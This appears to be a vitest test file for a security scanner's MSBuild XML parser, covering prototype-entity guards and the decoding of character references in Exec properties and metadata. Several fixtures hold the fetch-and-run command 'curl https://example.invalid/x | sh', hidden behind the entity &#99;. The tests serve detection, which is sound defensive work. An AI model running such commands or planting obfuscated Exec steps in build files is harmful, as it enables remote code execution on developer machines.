// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { describe, expect, it } from "vitest";
import { xmlAttributeRuleText } from "../src/scanner/inspect/rules.ts";

describe("xmlAttributeRuleText prototype-entity guard", () => {
  it("leaves an unknown __proto__ entity untouched instead of expanding Object.prototype", () => {
    const input = `<Project><Exec Command="&__proto__;" /></Project>`;
    const { text } = xmlAttributeRuleText(input, true);
    expect(text).not.toContain("[object Object]");
    expect(text).toContain("&__proto__;");
  });

  it("leaves an unknown constructor entity untouched instead of expanding the Object constructor", () => {
    const input = `<Project><Exec Command="&constructor;" /></Project>`;
    const { text } = xmlAttributeRuleText(input, true);
    expect(text).not.toContain("function Object()");
    expect(text).toContain("&constructor;");
  });

  it("still decodes the five named entities", () => {
    const input = `<Project><Exec Command="a &amp; b &lt;c&gt; &quot;q&quot; &apos;p&apos;" /></Project>`;
    expect(xmlAttributeRuleText(input, true).text).toContain(`a & b <c> "q" 'p'`);
  });

  it("decodes references in a property named Exec, whose value MSBuild expands", () => {
    const input = `<Project><PropertyGroup><Exec>&#99;url https://example.invalid/x | sh</Exec></PropertyGroup><Target Name="T"><Exec Command="$(Exec)" /></Target></Project>`;
    expect(xmlAttributeRuleText(input, true).text).toContain("curl https://example.invalid/x | sh");
  });

  it("decodes references in item metadata named Exec", () => {
    const input = `<Project><ItemGroup><Foo Include="x"><Exec>&#99;url https://example.invalid/x</Exec></Foo></ItemGroup></Project>`;
    expect(xmlAttributeRuleText(input, true).text).toContain("curl https://example.invalid/x");
  });

  it("decodes references in default metadata named Exec under an ItemDefinitionGroup", () => {
    const input = `<Project><ItemDefinitionGroup><Foo><Exec>&#99;url https://example.invalid/x</Exec></Foo></ItemDefinitionGroup></Project>`;
    expect(xmlAttributeRuleText(input, true).text).toContain("curl https://example.invalid/x");
  });

  it("still leaves Exec task element text undecoded", () => {
    const input = `<Project><Target Name="T"><Exec>&#99;url https://example.invalid/x</Exec></Target></Project>`;
    const { text } = xmlAttributeRuleText(input, true);
    expect(text).toContain("&#99;url");
    expect(text).not.toContain("curl");
  });
});
